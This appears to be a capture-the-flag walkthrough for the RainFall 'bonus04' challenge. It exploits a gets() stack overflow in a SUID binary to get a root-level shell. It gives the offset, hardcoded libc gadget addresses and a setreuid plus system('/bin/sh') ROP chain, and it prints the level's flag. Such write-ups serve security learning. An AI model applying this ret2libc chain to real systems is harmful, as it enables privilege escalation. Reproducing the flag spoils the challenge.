# RainFall bonus04 — `matrix` (no-canary gets ret2libc)

- **Goal**: Exploit the SUID binary `/home/bonus04/matrix` (SUID flagbonus04, uid 1031) to get a shell and read `/home/flagbonus04/.pass`.
- **Flag**: `d2wlrk7cuuruus7iwfayjdjaiwagj7dl`
- **Vulnerability**: `gets(buf)` in `handle_input` — a plain stack overflow (offset 120).
- **Technique**: overwrite the return address directly → `setreuid(1031,1031)` + `system("/bin/sh")` ROP.
- **Significance**: the elaborate **djb2 hash table is a decoy**. No canary → the most concise in the series.

---

## 1. Protections

| Protection | State | Impact |
| --- | --- | --- |
| **Stack Canary** | **None** | overwrite the return address directly → no leak needed |
| NX | Enabled | ROP |
| **PIE** | **None** (0x400000) | binary addresses fixed |
| **RELRO** | **None** | GOT writable (unused — ROP is simpler) |
| ASLR | Disabled (`=0`) | libc fixed `0x7ffff7c00000` |

> **No canary + No PIE + No RELRO** = a textbook stack-overflow environment.

---

## 2. Structure & Vulnerability

`init_table`'s djb2 hash table / `insert` / `lookup` are **all a decoy** — irrelevant to the exploit.

```c
// handle_input:  (main -> init_table -> print_banner -> handle_input)
char buf[...];                   // rbp-0x70
gets(buf);                       // (1) unbounded overflow, no canary
if      (strncmp(buf, "GET", 4)==0) lookup(...);
else if (strncmp(buf, "SET", 4)==0) insert(...);
else    puts("unknown command");
return;                          // (2) branch via the overwritten return address
```

Return address = `rbp+0x8` → **0x78 = 120 bytes** from the buffer. No canary, so overwrite it directly.
Make the first 4 bytes differ from the commands (`"AAAA"`) → `unknown command` → **normal return** → ROP.

---

## 3. ROP Chain (`main` has no `setreuid` → do it directly)

```
setreuid(1031, 1031)
pop rdi ; &"/bin/sh"
system                      (0 alignment rets here)
```
**Full payload**: `b"A"*0x78 + ROP` → a single `gets` input.

- No PIE + ASLR off → all libc addresses **hardcoded**: `pop rdi`=`0x7ffff7d0f84b`, `pop rsi`=`0x7ffff7d10b3d`, `setreuid`=`0x7ffff7d27330`, `system`=`0x7ffff7c58750`, `/bin/sh`=`0x7ffff7dcc42f`.
- No canary, so no leak/flakiness — a clean single-shot. `gets` payload is `0x0a`-free; alignment is hardcoded 0. Delivery: pwntools + SSH.

---

## 4. Attack chain

```
gets(rbp-0x70) <- "A"*120 + ROP   (no canary: return address directly)
  "AAAA..." -> "unknown command" -> handle_input returns
return -> setreuid(1031,1031); pop rdi &"/bin/sh"; system
  -> cat /home/flagbonus04/.pass
```

---

## 5. Likely Q&A

- **The real vuln?** → Not the hash table but the `gets` BOF in `handle_input` (offset 120). The elaborate data structure is a decoy.
- **Why no leak?** → No canary + No PIE + ASLR off → all addresses fixed, just `padding + ROP`.
- **Why return without crashing?** → First 4B made non-command → `unknown command` path → normal `ret`.

## References
- `gets` hazard: https://man7.org/linux/man-pages/man3/gets.3.html
- ret2libc: https://ir0nstone.gitbook.io/notes/binexp/stack/return-oriented-programming/ret2libc
- djb2 hash: http://www.cse.yorku.ca/~oz/hash.html

> **Fact-check**: offset (120), libc addresses, flagbonus04 uid (1031) — measured on this machine (ASLR off, glibc 2.39).
